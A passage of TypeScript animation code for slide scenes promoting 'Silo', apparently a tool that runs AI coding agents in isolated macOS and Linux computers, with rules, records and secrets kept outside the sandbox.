      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div style="position:absolute;inset:0;display:grid;grid-template-columns:0.92fr 1.18fr;align-items:center;padding:70px 120px 100px 120px;gap:40px;">
          <div id="f-copy">
            <h2 class="st-serif" style="font-size:74px;line-height:1.1;margin-bottom:36px;">Control moves <span class="st-serif-gold">outside their reach.</span></h2>
            <div id="f-pills" style="display:flex;flex-direction:column;align-items:flex-start;gap:16px;">
              <span class="st-pill st-pill-ok" style="font-size:20px;padding:11px 22px;">${E.svgIcon('shield', 19, 'var(--st-ok)')} Exact boundary rules</span>
              <span class="st-pill st-pill-amber" style="font-size:20px;padding:11px 22px;">${E.svgIcon('filetext', 19, 'var(--st-accent-hi)')} Untamperable outside record</span>
              <span class="st-pill st-pill-info" style="font-size:20px;padding:11px 22px;">${E.svgIcon('key', 19, 'var(--st-info)')} Off-computer secrets</span>
            </div>
          </div>

          <div style="display:flex;align-items:center;justify-content:center;">
            <svg width="860" height="720" viewBox="0 0 860 720" style="overflow:visible;">
              <defs>
                <radialGradient id="fHalo" cx="50%" cy="50%" r="50%">
                  <stop offset="0%" style="stop-color:var(--st-accent);stop-opacity:0.18"/>
                  <stop offset="68%" style="stop-color:var(--st-accent);stop-opacity:0.04"/>
                  <stop offset="100%" style="stop-color:var(--st-accent);stop-opacity:0"/>
                </radialGradient>
              </defs>
              <circle id="f-halo" cx="420" cy="360" r="350" fill="url(#fHalo)"/>

              <rect id="f-outer-bg" x="58" y="48" width="710" height="624" rx="36" fill="var(--st-svg-bg)"/>
              <rect id="f-outer-ring" x="58" y="48" width="710" height="624" rx="36" fill="none" stroke="var(--st-accent)" stroke-width="3"/>

              <g id="f-out-lbl">
                <rect x="208" y="23" width="410" height="50" rx="25" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.6"/>
                <text x="413" y="55" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="500" letter-spacing="1.2">SILO · PRIMITIVES OUTSIDE</text>
              </g>

              <g id="f-inner">
                <rect x="172" y="168" width="480" height="384" rx="24" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="2" stroke-dasharray="8 6"/>
                <text x="412" y="300" text-anchor="middle" fill="var(--st-ink)" font-size="40" font-weight="500">Isolated Computer</text>
                <text x="412" y="348" text-anchor="middle" fill="var(--st-muted)" font-size="24">Your usual tools · full access</text>

                <rect x="236" y="398" width="352" height="58" rx="12" fill="var(--st-bad-wash)" stroke="var(--st-bad-border)"/>
                <text x="412" y="434" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="20">cannot reach Silo</text>
              </g>

              <g id="f-edge-net">
                <line x1="652" y1="274" x2="768" y2="274" stroke="var(--st-accent)" stroke-width="2.8"/>
                <circle cx="768" cy="274" r="10" fill="var(--st-accent)"/>
                <circle id="f-net-pulse" cx="768" cy="274" r="18" fill="none" stroke="var(--st-accent)" stroke-width="1.8"/>
                <rect x="636" y="206" width="188" height="46" rx="10" fill="var(--st-svg-surface)" stroke="var(--st-accent-border)" stroke-width="1.5"/>
                <text x="730" y="236" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19">NETWORK</text>
              </g>

              <g id="f-edge-disk">
                <line x1="652" y1="454" x2="768" y2="454" stroke="var(--st-ok)" stroke-width="2.8"/>
                <circle cx="768" cy="454" r="10" fill="var(--st-ok)"/>
                <circle id="f-disk-pulse" cx="768" cy="454" r="18" fill="none" stroke="var(--st-ok)" stroke-width="1.8"/>
                <rect x="626" y="476" width="214" height="46" rx="10" fill="var(--st-svg-surface)" stroke="var(--st-ok-border)" stroke-width="1.5"/>
                <text x="733" y="506" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="19">VIRTUAL DISK</text>
              </g>
            </svg>
          </div>
        </div>
      `;

      const copy = root.querySelector<HTMLElement>('#f-copy');
      const pills = root.querySelector<HTMLElement>('#f-pills');
      const halo = root.querySelector('#f-halo');
      const outerBg = root.querySelector('#f-outer-bg');
      const outerRing = root.querySelector('#f-outer-ring');
      const outLbl = root.querySelector<SVGElement>('#f-out-lbl');
      const inner = root.querySelector<SVGElement>('#f-inner');
      const eNet = root.querySelector<SVGElement>('#f-edge-net');
      const eDisk = root.querySelector<SVGElement>('#f-edge-disk');
      const netPulse = root.querySelector('#f-net-pulse');
      const diskPulse = root.querySelector('#f-disk-pulse');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 950, y: 540, z: 0.98 },
          { t: l1 + 1.2, x: 960, y: 540, z: 1.005 },
          { t: meta.duration + 0.3, x: 970, y: 536, z: 1.03 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(copy, lt, -0.05, { x: -24, y: 0, dur: 0.65 });
        E.reveal(pills, lt, l1 + 0.35, { y: 18, dur: 0.65 });

        E.reveal(inner, lt, l0 + 0.05, { scale: 0.94, y: 0, dur: 0.65 });
        const ringP = E.P(lt, l1 - 0.15, 1.15, E.easeOutQuint);
        E.setOp(outerBg, ringP);
        E.setStrokeDraw(outerRing, 2700, ringP);
        E.setOp(halo, ringP * (0.85 + 0.15 * Math.sin(mt * 2.8)));
        E.reveal(outLbl, lt, l1 + 0.2, { y: -14, dur: 0.58 });
        E.reveal(eNet, lt, l1 + 0.55, { x: 20, y: 0, dur: 0.58 });
        E.reveal(eDisk, lt, l1 + 0.85, { x: 20, y: 0, dur: 0.58 });

        const rp = ((mt * 0.72) % 1 + 1) % 1;
        E.setAttr(netPulse, 'r', (10 + rp * 22).toFixed(3));
        E.setOp(netPulse, (1 - rp) * 0.85);
        const rp2 = ((mt * 0.72 + 0.5) % 1 + 1) % 1;
        E.setAttr(diskPulse, 'r', (10 + rp2 * 22).toFixed(3));
        E.setOp(diskPulse, (1 - rp2) * 0.85);
      };
    },

    computers(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="c-hdr" style="position:absolute;top:70px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">macOS and Linux computers with <span class="st-serif-gold">real desktops</span></h2>
        </div>

        <div style="position:absolute;left:110px;right:110px;top:188px;display:grid;grid-template-columns:1fr 1.12fr;gap:28px;height:566px;">
          <div id="c-linux" class="st-card" style="padding:26px 28px;display:flex;flex-direction:column;">
            <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:18px;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('terminal', 24, 'var(--st-ok)')}
                <span style="font-size:26px;font-weight:500;">Linux</span>
              </div>
              <span class="st-pill st-pill-ok">localhost:3000</span>
            </div>

            <div class="st-well" style="padding:24px 26px;flex:1;font-family:var(--mono);font-size:20px;line-height:1.85;color:var(--st-code-ink);display:flex;flex-direction:column;justify-content:space-between;">
              <div>
                <div id="c-t1"><span style="color:var(--st-ok);">$</span> npm test &amp;&amp; docker compose up -d</div>
                <div id="c-t2" style="color:var(--st-ok);">✓ 148 tests passed · :3000</div>
                <div id="c-t3" style="margin-top:14px;"><span style="color:var(--st-ok);">$</span> sudo apt-get install -y sqlite3</div>
                <div id="c-t4" style="color:var(--st-accent-hi);">✓ sqlite3 installed · full access</div>
              </div>
              <div>
                <div style="display:flex;justify-content:space-between;font-size:19px;color:var(--st-muted);margin-bottom:10px;">
                  <span>BUILD</span>
                  <span id="c-pct">0%</span>
                </div>
                <div style="height:8px;border-radius:999px;background:var(--st-svg-bar-track);overflow:hidden;">
                  <div id="c-bar" style="height:100%;width:100%;transform-origin:0 50%;transform:scaleX(0);background:linear-gradient(90deg,var(--st-ok-bright),var(--st-info-bright));border-radius:999px;"></div>
                </div>
              </div>
            </div>
          </div>

          <div id="c-mac" class="st-card-info" style="padding:26px 28px;display:flex;flex-direction:column;">
            <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:18px;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('monitor', 24, 'var(--st-info)')}
                <span style="font-size:26px;font-weight:500;">macOS Desktop</span>
              </div>
              <span class="st-pill st-pill-amber">● recorded outside</span>
            </div>

            <div class="st-well" style="position:relative;flex:1;overflow:hidden;background:var(--st-svg-desktop-bg);">
              <div style="position:absolute;left:22px;top:26px;width:506px;height:400px;border-radius:14px;background:var(--st-surface);border:1.5px solid var(--st-line-hi);overflow:hidden;">
                <div style="height:44px;padding:0 14px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;gap:10px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                  <span class="st-mono" style="font-size:19px;color:var(--st-muted);background:var(--st-well);padding:4px 12px;border-radius:6px;flex:1;">localhost:3000/checkout</span>
                </div>
                <div style="padding:24px;">
                  <div style="font-size:24px;font-weight:500;margin-bottom:16px;">Browser E2E</div>
                  <div style="height:12px;width:74%;border-radius:6px;background:var(--st-svg-bar-track);margin-bottom:12px;"></div>
                  <div style="height:12px;width:54%;border-radius:6px;background:var(--st-svg-bar-track);opacity:0.7;margin-bottom:26px;"></div>
                  <div id="c-vbtn" style="display:inline-flex;padding:12px 22px;border-radius:10px;background:var(--st-info-wash-strong);border:1.5px solid var(--st-info-border);font-family:var(--mono);font-size:19px;color:var(--st-info);">
                    Run visual check
                  </div>
                  <div id="c-vpass" style="margin-top:20px;font-family:var(--mono);font-size:20px;color:var(--st-ok);opacity:0;">✓ Verified</div>
                </div>
              </div>

              <div style="position:absolute;right:20px;top:24px;width:248px;height:404px;border-radius:28px;background:var(--st-surface-soft);border:2px solid var(--st-line-hi);padding:16px 14px;display:flex;flex-direction:column;justify-content:space-between;">
                <div style="width:54px;height:6px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
                <div style="flex:1;margin:14px 0;border-radius:16px;background:var(--st-surface);border:1px solid var(--st-line);padding:14px;display:flex;flex-direction:column;justify-content:space-between;">
                  <div class="st-mono" style="font-size:19px;color:var(--st-info);">iOS Simulator</div>
                  <div style="height:106px;border-radius:12px;background:linear-gradient(135deg,var(--st-accent-wash-strong),var(--st-info-wash-strong));border:1px solid var(--st-accent-border);"></div>
                  <div style="height:44px;border-radius:10px;background:var(--st-ok-wash-strong);border:1px solid var(--st-ok-border);display:flex;align-items:center;justify-content:center;font-family:var(--mono);font-size:19px;color:var(--st-ok);">Tap Verified</div>
                </div>
                <div style="width:68px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
              </div>

              <svg id="c-cursor" width="30" height="30" viewBox="0 0 24 24" style="position:absolute;left:0;top:0;pointer-events:none;will-change:transform;filter:var(--st-cursor-shadow);">
                <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-cursor-fill)" stroke="var(--st-cursor-stroke)" stroke-width="1.5"/>
              </svg>
            </div>
          </div>
        </div>

        <div style="position:absolute;left:110px;right:110px;top:782px;display:grid;grid-template-columns:repeat(3,1fr);gap:24px;">
          <div id="c-b1" class="st-card-soft" style="padding:20px 26px;display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:14px;">${E.svgIcon('monitor', 24, 'var(--st-ok)')}<span style="font-size:22px;font-weight:500;">Your mouse</span></div>
            <span class="st-pill st-pill-ok">untouched</span>
          </div>
          <div id="c-b2" class="st-card-soft" style="padding:20px 26px;display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:14px;">${E.svgIcon('key', 24, 'var(--st-accent)')}<span style="font-size:22px;font-weight:500;">Your keys</span></div>
            <span class="st-pill st-pill-amber">outside</span>
          </div>
          <div id="c-b3" class="st-card-soft" style="padding:20px 26px;display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:14px;">${E.svgIcon('lock', 24, 'var(--st-info)')}<span style="font-size:22px;font-weight:500;">Host files</span></div>
            <span class="st-pill st-pill-info">unreachable</span>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#c-hdr');
      const cLinux = root.querySelector<HTMLElement>('#c-linux');
      const cMac = root.querySelector<HTMLElement>('#c-mac');
      const lines = [1, 2, 3, 4].map((i) => root.querySelector<HTMLElement>(`#c-t${i}`));
      const bar = root.querySelector<HTMLElement>('#c-bar');
      const pct = root.querySelector('#c-pct');
      const cursor = root.querySelector<SVGElement>('#c-cursor');
      const vbtn = root.querySelector<HTMLElement>('#c-vbtn');
      const vpass = root.querySelector<HTMLElement>('#c-vpass');
      const b1 = root.querySelector<HTMLElement>('#c-b1');
      const b2 = root.querySelector<HTMLElement>('#c-b2');
      const b3 = root.querySelector<HTMLElement>('#c-b3');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 545, z: 0.985 },
          { t: l1, x: 960, y: 538, z: 1.005 },
          { t: meta.duration + 0.3, x: 960, y: 552, z: 1.022 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.6 });
        E.reveal(cLinux, lt, l0 + 0.05, { x: -24, y: 0, dur: 0.65 });
        E.reveal(cMac, lt, l0 + 0.25, { x: 24, y: 0, dur: 0.65 });

        lines.forEach((el, idx) => E.reveal(el, lt, l0 + 0.7 + idx * 0.72, { y: 10, dur: 0.45 }));

        const bp = E.P(lt, l0 + 0.9, 6.2, E.easeInOutQuart);
        E.setTf(bar, `scaleX(${bp.toFixed(4)})`);
        E.setText(pct, `${Math.round(bp * 100)}%`);

        const uA = E.P(lt, l0 + 1.0, 2.2, E.easeInOutQuart);
        const uB = E.P(lt, l1 + 0.4, 2.4, E.easeInOutQuart);
        const cx = E.lerp(E.lerp(380, 145, uA), 650, uB);
        const cy = E.lerp(E.lerp(300, 238, uA), 332, uB);
        E.setTf(cursor, `translate3d(${cx.toFixed(3)}px, ${cy.toFixed(3)}px, 0)`);

        const clicked = E.P(lt, l0 + 3.1, 0.45, E.easeOutQuint);
        E.setStyle(vbtn, 'background', clicked > 0.3 ? 'var(--st-ok-wash-strong)' : 'var(--st-info-wash-strong)');
        E.setStyle(vbtn, 'borderColor', E.lerpToken('info', 'ok', clicked));
        E.setStyle(vbtn, 'color', clicked > 0.3 ? 'var(--st-ok)' : 'var(--st-info)');
        E.setOp(vpass, clicked);

        E.reveal(b1, lt, l1 + 1.15, { y: 20, dur: 0.55 });
        E.reveal(b2, lt, l1 + 1.95, { y: 20, dur: 0.55 });
        E.reveal(b3, lt, l1 + 2.75, { y: 20, dur: 0.55 });
      };
    },

    truth(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="t-hdr" style="position:absolute;top:70px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Facts trigger rules, and <span class="st-serif-gold">guesses only protect.</span></h2>
        </div>

        <div style="position:absolute;left:110px;right:110px;top:192px;display:grid;grid-template-columns:1.06fr 1fr;gap:30px;height:680px;">
          <div id="t-rec" class="st-card" style="padding:30px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:24px;font-weight:500;">Outside Record</span>
              <svg width="92" height="18" viewBox="0 0 92 18">
                <line x1="4" y1="9" x2="88" y2="9" stroke="var(--st-line-hi)" stroke-width="2.2"/>
                <circle id="t-dot" cx="12" cy="9" r="5.5" fill="var(--st-accent)"/>
              </svg>
            </div>

            <div style="display:flex;flex-direction:column;gap:18px;flex:1;justify-content:center;">
              <div id="t-ev1" class="st-well" style="padding:22px 24px;display:flex;align-items:center;justify-content:space-between;">
                <div class="st-mono" style="font-size:20px;color:var(--st-ink);">POST api.anthropic.com</div>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
              <div id="t-ev2" class="st-well" style="padding:22px 24px;display:flex;align-items:center;justify-content:space-between;">
                <div class="st-mono" style="font-size:20px;color:var(--st-ink);">edit src/auth.ts · rename schema.sql</div>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
              <div id="t-ev3" class="st-well" style="padding:22px 24px;display:flex;align-items:center;justify-content:space-between;">
                <div class="st-mono" style="font-size:20px;color:var(--st-muted);">"All tests passed"</div>
                <span class="st-pill st-pill-muted">REPORT</span>
              </div>
              <div id="t-ev4" class="st-well" style="padding:22px 24px;display:flex;align-items:center;justify-content:space-between;">
                <div class="st-mono" style="font-size:20px;color:var(--st-violet-soft);">Suspicious tool call</div>
                <span class="st-pill st-pill-violet">OPINION</span>
              </div>
            </div>
          </div>

          <div style="display:flex;flex-direction:column;gap:26px;">
            <div id="t-facts" class="st-card-ok" style="flex:1;padding:34px 36px;display:flex;flex-direction:column;justify-content:center;gap:28px;">
              <div style="display:flex;align-items:center;gap:14px;">
                <span class="st-pill st-pill-ok">EXACT FACTS</span>
                <span style="font-size:30px;font-weight:500;">→ Hard rules</span>
              </div>
              <div style="display:flex;flex-wrap:wrap;gap:14px;">
                <span class="st-pill st-pill-ok" style="font-size:19px;padding:11px 20px;">Open / Limited / Closed</span>
                <span class="st-pill st-pill-ok" style="font-size:19px;padding:11px 20px;">Allow · Hold · Deny</span>
                <span class="st-pill st-pill-info" style="font-size:19px;padding:11px 20px;">Off-computer secrets</span>
              </div>
            </div>

            <div id="t-guess" class="st-card-amber" style="flex:1.12;padding:34px 36px;display:flex;flex-direction:column;justify-content:center;gap:24px;">
              <div style="display:flex;align-items:center;gap:14px;">
                <span class="st-pill st-pill-violet">GUESSES</span>
                <span style="font-size:30px;font-weight:500;">→ Precautions only</span>
              </div>
              <div style="display:flex;flex-wrap:wrap;gap:12px;">
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:10px 18px;">${E.svgIcon('pause', 16, 'var(--st-accent-hi)')} Hold</span>
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:10px 18px;">${E.svgIcon('rotate', 16, 'var(--st-accent-hi)')} Checkpoint</span>
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:10px 18px;">${E.svgIcon('clock', 16, 'var(--st-accent-hi)')} Pause</span>
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:10px 18px;">${E.svgIcon('alert', 16, 'var(--st-accent-hi)')} Alert</span>
              </div>
              <div id="t-never" style="padding:16px 20px;border-radius:12px;background:var(--st-bad-wash);border:1.5px solid var(--st-bad-border);text-align:center;">
                <span class="st-mono" style="font-size:19px;color:var(--st-bad);font-weight:500;">✕ NEVER GRANT · NEVER DESTROY</span>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#t-hdr');
      const rec = root.querySelector<HTMLElement>('#t-rec');
      const evs = [1, 2, 3, 4].map((i) => root.querySelector<HTMLElement>(`#t-ev${i}`));
      const dot = root.querySelector('#t-dot');
      const facts = root.querySelector<HTMLElement>('#t-facts');
      const guess = root.querySelector<HTMLElement>('#t-guess');
      const never = root.querySelector<HTMLElement>('#t-never');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l1, x: 955, y: 540, z: 1.006 },
          { t: meta.duration + 0.3, x: 972, y: 544, z: 1.026 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.6 });
        E.reveal(rec, lt, l0 + 0.05, { x: -24, y: 0, dur: 0.65 });
        evs.forEach((el, idx) => E.reveal(el, lt, l0 + 0.45 + idx * 0.78, { y: 14, dur: 0.5 }));

        const u = ((mt * 0.85) % 1 + 1) % 1;
        E.setAttr(dot, 'cx', (10 + u * 72).toFixed(3));

        E.reveal(facts, lt, l1 - 0.1, { x: 26, y: 0, dur: 0.62 });
        E.reveal(guess, lt, l1 + 1.55, { x: 26, y: 0, dur: 0.65 });
        E.reveal(never, lt, l1 + 4.1, { y: 12, dur: 0.55 });
      };
    },

    scale(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="s-hdr" style="position:absolute;top:70px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Rewind, fork, share recipes and <span class="st-serif-gold">add extensions.</span></h2>
        </div>

        <div style="position:absolute;left:110px;right:110px;top:188px;display:grid;grid-template-columns:1fr 1fr;grid-template-rows:328px 338px;gap:26px;">
          <div id="s-c1" class="st-card-amber" style="padding:28px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('rotate', 22, 'var(--st-accent)')}
              <span style="font-size:25px;font-weight:500;">One-click rewind</span>
            </div>
            <svg width="760" height="190" viewBox="0 0 760 190" style="display:block;margin:auto;">
              <line x1="48" y1="126" x2="710" y2="126" stroke="var(--st-line-hi)" stroke-width="3.5"/>
              <line x1="48" y1="126" x2="410" y2="126" stroke="var(--st-ok)" stroke-width="3.5"/>
              <line x1="410" y1="126" x2="660" y2="126" stroke="var(--st-bad)" stroke-width="3" stroke-dasharray="7 6"/>
              <path id="s-rw-arc" d="M 660 110 Q 535 16 416 108" fill="none" stroke="var(--st-accent)" stroke-width="3.6" stroke-linecap="round"/>
              <circle cx="96" cy="126" r="12" fill="var(--st-ok)"/>
              <text x="96" y="168" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">ck-01</text>
              <circle cx="410" cy="126" r="14" fill="var(--st-accent)" stroke="var(--st-svg-ring-stroke)" stroke-width="2.8"/>
              <text x="410" y="168" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19">clean</text>
              <circle cx="660" cy="126" r="12" fill="var(--st-bad)"/>
              <text x="660" y="168" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19">broken</text>
            </svg>
          </div>

          <div id="s-c2" class="st-card-info" style="padding:28px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('branch', 22, 'var(--st-info)')}
              <span style="font-size:25px;font-weight:500;">Fork in seconds</span>
            </div>
            <svg width="760" height="190" viewBox="0 0 760 190" style="display:block;margin:auto;">
              <path id="s-fk-1" d="M 192 95 C 320 95, 350 48, 476 48" fill="none" stroke="var(--st-info)" stroke-width="3.2"/>
              <path id="s-fk-2" d="M 192 95 C 320 95, 350 142, 476 142" fill="none" stroke="var(--st-ok)" stroke-width="3.2"/>
              <rect x="28" y="64" width="164" height="62" rx="14" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="1.8"/>
              <text x="110" y="102" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="20">api-dev</text>

              <rect x="476" y="18" width="256" height="60" rx="14" fill="var(--st-svg-info)" stroke="var(--st-info-border)" stroke-width="1.6"/>
              <text x="604" y="55" text-anchor="middle" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="19">fork-a · peer</text>

              <rect x="476" y="112" width="256" height="60" rx="14" fill="var(--st-svg-ok)" stroke="var(--st-ok-border)" stroke-width="1.6"/>
              <text x="604" y="149" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="19">fork-b · compare</text>
            </svg>
          </div>

          <div id="s-c3" class="st-card" style="padding:28px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('filetext', 22, 'var(--st-ink)')}
              <span style="font-size:25px;font-weight:500;">Plain-text recipes</span>
            </div>
            <div class="st-well" style="padding:22px 26px;font-family:var(--mono);font-size:20px;line-height:1.8;color:var(--st-code-ink);">
              <div><span style="color:var(--st-accent-hi);">from</span> macos-15</div>
              <div><span style="color:var(--st-accent-hi);">add</span>  node-26, postgres-17</div>
              <div><span style="color:var(--st-accent-hi);">net</span>  limited</div>
              <div><span style="color:var(--st-ok);">ext</span>  spend-budget($25/day)</div>
            </div>
          </div>

          <div id="s-c4" class="st-card-violet" style="padding:28px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('pkg', 22, 'var(--st-violet)')}
              <span style="font-size:25px;font-weight:500;">Isolated extensions</span>
            </div>
            <div style="display:flex;flex-direction:column;gap:14px;">
              <div class="st-well" style="padding:18px 22px;display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:19px;font-weight:500;">Spend budgets</span>
                <span class="st-pill st-pill-ok">ships with Silo</span>
              </div>
              <div class="st-well" style="padding:18px 22px;display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:19px;font-weight:500;">Claims vs. facts</span>
                <span class="st-pill st-pill-violet">extension</span>
              </div>
              <div class="st-well" style="padding:18px 22px;display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:19px;font-weight:500;">Package-age gate</span>
                <span class="st-pill st-pill-violet">own computer</span>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#s-hdr');
      const c1 = root.querySelector<HTMLElement>('#s-c1');
      const c2 = root.querySelector<HTMLElement>('#s-c2');
      const c3 = root.querySelector<HTMLElement>('#s-c3');
      const c4 = root.querySelector<HTMLElement>('#s-c4');
      const rwArc = root.querySelector('#s-rw-arc');
      const fk1 = root.querySelector('#s-fk-1');
      const fk2 = root.querySelector('#s-fk-2');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l1, x: 960, y: 536, z: 1.005 },
          { t: meta.duration + 0.3, x: 960, y: 552, z: 1.024 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.6 });
        E.reveal(c1, lt, l0 + 0.05, { y: 22, dur: 0.62 });
        E.reveal(c2, lt, l0 + 1.85, { y: 22, dur: 0.62 });
        E.reveal(c3, lt, l1 - 0.05, { y: 22, dur: 0.62 });
        E.reveal(c4, lt, l1 + 1.55, { y: 22, dur: 0.65 });

        E.setStrokeDraw(rwArc, 340, E.P(lt, l0 + 0.65, 1.15, E.easeOutQuint));
        E.setStrokeDraw(fk1, 340, E.P(lt, l0 + 2.2, 0.95, E.easeOutQuint));
        E.setStrokeDraw(fk2, 340, E.P(lt, l0 + 2.45, 0.95, E.easeOutQuint));
      };
    },

    close(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l0End = LE(meta, 0);
      const swapT = l0End - 0.15;

      root.innerHTML = `
        <div id="cl-a" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:70px;text-align:center;">
          <h2 class="st-serif" style="font-size:70px;line-height:1.18;max-width:1420px;">
            Let your agents run at full speed,<br/>
            <span class="st-serif-gold">with your rules enforced from outside.</span>
          </h2>
          <svg width="360" height="24" viewBox="0 0 360 24" style="margin-top:34px;">
            <line id="cl-rule" x1="20" y1="12" x2="340" y2="12" stroke="var(--st-accent)" stroke-width="2.2" stroke-linecap="round"/>
          </svg>
        </div>

        <div id="cl-b" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:36px;text-align:center;">
          <div id="cl-halo" style="position:absolute;width:620px;height:620px;border-radius:50%;background:radial-gradient(circle, var(--st-halo-amber), transparent 64%);pointer-events:none;"></div>
          <div style="display:flex;align-items:center;gap:28px;position:relative;z-index:2;color:var(--st-ink);">
            ${E.SILO_MARK(112, ['cl-arc1', 'cl-arc2', 'cl-arc3'])}
            <span id="cl-word" style="font-family:var(--sans);font-size:84px;font-weight:500;letter-spacing:-3.2px;color:var(--st-ink);">Silo</span>
          </div>
          <div id="cl-url" class="st-mono st-export-only" style="margin-top:34px;font-size:20px;letter-spacing:0.12em;color:var(--st-muted);position:relative;z-index:2;">
            silo.amontlabs.com &nbsp;&nbsp;·&nbsp;&nbsp; github.com/amontlabs/silo
          </div>
        </div>
      `;

      const clA = root.querySelector<HTMLElement>('#cl-a');
      const clRule = root.querySelector('#cl-rule');
      const clB = root.querySelector<HTMLElement>('#cl-b');
      const clHalo = root.querySelector<HTMLElement>('#cl-halo');
      const arc1 = root.querySelector('#cl-arc1');
      const arc2 = root.querySelector('#cl-arc2');
      const arc3 = root.querySelector('#cl-arc3');
      const clWord = root.querySelector<HTMLElement>('#cl-word');
      const clUrl = root.querySelector<HTMLElement>('#cl-url');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: swapT, x: 960, y: 540, z: 1.012 },
          { t: meta.duration, x: 960, y: 540, z: 1.032 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.beat(clA, lt, l0 - 0.15, swapT, { inDur: 0.72, outDur: 0.62, yIn: 24, yOut: -20 });
        E.setStrokeDraw(clRule, 320, E.P(lt, l0 + 0.55, 1.35, E.easeOutQuint));

        const bStart = swapT + 0.2;
        E.beat(clB, lt, bStart, null, { inDur: 0.85, yIn: 20, sIn: 0.96 });
        E.setStrokeDraw(arc1, 220, E.P(lt, bStart + 0.05, 0.95, E.easeOutQuint));
        E.setStrokeDraw(arc2, 155, E.P(lt, bStart + 0.22, 0.88, E.easeOutQuint));
        E.setStrokeDraw(arc3, 90, E.P(lt, bStart + 0.38, 0.82, E.easeOutQuint));
        E.reveal(clWord, lt, bStart + 0.24, { x: 18, y: 0, dur: 0.72 });
        E.reveal(clUrl, lt, bStart + 0.62, { y: 14, dur: 0.72 });
